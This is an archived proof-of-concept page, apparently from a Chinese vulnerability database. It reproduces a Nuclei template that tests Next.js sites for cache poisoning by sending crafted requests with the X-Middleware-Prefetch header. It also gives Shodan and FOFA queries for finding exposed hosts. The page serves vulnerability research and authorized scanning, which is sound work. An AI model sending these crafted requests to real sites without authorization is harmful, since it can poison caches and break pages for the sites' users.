---
title: 'nextjs-middleware-cache: Next.js - Cache Poisoning'
cve: ''
severity: 高危
type: ''
vendor: vercel
product: nextjs-middleware-cache
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/nextjs/nextjs-middleware-cache.yaml
biupoc_url: https://poc.biu.life/ti/J58hTZvVL3sK-auKvObYoCRhhmFqcymxR3alZPE3zXGJMTdQuQ6hPGKgynRMUpvmkKPK9n20cc1zYfVc-veIgbwE6YSlGQ
references:
- https://zhero-web-sec.github.io/research-and-things/nextjs-and-cache-poisoning-a-quest-for-the-black-hole
- https://zeropath.com/blog/nextjs-cache-poisoning-cve-2025-49826
- https://github.com/advisories/GHSA-3g8h-86w9-wvmq
- https://github.com/advisories/GHSA-gp8f-8m3g-qvj9
- https://nvd.nist.gov/vuln/detail/CVE-2025-49826
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/nextjs/nextjs-middleware-cache.yaml
- https://s4e.io/tools/next-js-cache-poisoning-scanner
- https://zhero-web-sec.github.io/research-and-things/nextjs-cache-and-chains-the-stale-elixir
- https://advisories.gitlab.com/npm/next/CVE-2026-44572/
- https://vercel.com/changelog/cve-2025-49826
---

# nextjs-middleware-cache: Next.js - Cache Poisoning

> 数据来源：[BiuPoC](https://poc.biu.life/ti/J58hTZvVL3sK-auKvObYoCRhhmFqcymxR3alZPE3zXGJMTdQuQ6hPGKgynRMUpvmkKPK9n20cc1zYfVc-veIgbwE6YSlGQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：nextjs-middleware-cache
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Next.js is vulnerable to Cache Poisoning using X-Middleware-Prefetch.

## PoC

```yaml
id: nextjs-middleware-cache

info:
  name: Next.js - Cache Poisoning
  author: DhiyaneshDk
  severity: high
  description: |
     Next.js is vulnerable to Cache Poisoning using X-Middleware-Prefetch.
  reference:
    - https://zhero-web-sec.github.io/research-and-things/nextjs-and-cache-poisoning-a-quest-for-the-black-hole
  metadata:
    verified: true
    vendor: vercel
    product: next.js
    framework: node.js
    shodan-query:
      - http.html:"/_next/static"
      - cpe:"cpe:2.3:a:zeit:next.js"
    fofa-query: body="/_next/static"
  tags: nextjs,cache,vuln

variables:
  rand: "{{rand_text_numeric(5)}}"

http:
  - raw:
      - |
        GET /?cb={{rand}} HTTP/1.1
        Host: {{Hostname}}
        X-Middleware-Prefetch: 1
        Priority: u=1

      - |
        @timeout: 10s
        GET /?cb={{rand}} HTTP/1.1
        Host: {{Hostname}}
        X-Middleware-Prefetch: 1
        Priority: u=1

      - |
        @timeout: 10s
        GET /?cb={{rand}} HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - "status_code_2 == 200 && contains(all_headers_2, 'X-Middleware-Skip: 1') && !contains(cache_control_2, 'no-cache') && !contains(pragma_2, 'no-cache')"
          - "status_code_3 == 200 && contains(all_headers_3, 'X-Middleware-Skip: 1') && !contains(cache_control_3, 'no-cache') && !contains(pragma_3, 'no-cache')"
        condition: and
# digest: 490a0046304402201de2e605fd1dedf99328fc7a3049802725c96853d835abd9f1efced0f9ef602f022067fb135fa0fd70c30feaa06acd7354d69537cb778c66dd4e7acf828d7467b0d7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_nextjs-middleware-cache-next-js-cache-poisoning.yaml`](../../pocs/2025/2025_nextjs-middleware-cache-next-js-cache-poisoning.yaml)


## 参考链接

- https://zhero-web-sec.github.io/research-and-things/nextjs-and-cache-poisoning-a-quest-for-the-black-hole
- https://zeropath.com/blog/nextjs-cache-poisoning-cve-2025-49826
- https://github.com/advisories/GHSA-3g8h-86w9-wvmq
- https://github.com/advisories/GHSA-gp8f-8m3g-qvj9
- https://nvd.nist.gov/vuln/detail/CVE-2025-49826
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/nextjs/nextjs-middleware-cache.yaml
- https://s4e.io/tools/next-js-cache-poisoning-scanner
- https://zhero-web-sec.github.io/research-and-things/nextjs-cache-and-chains-the-stale-elixir
- https://advisories.gitlab.com/npm/next/CVE-2026-44572/
- https://vercel.com/changelog/cve-2025-49826
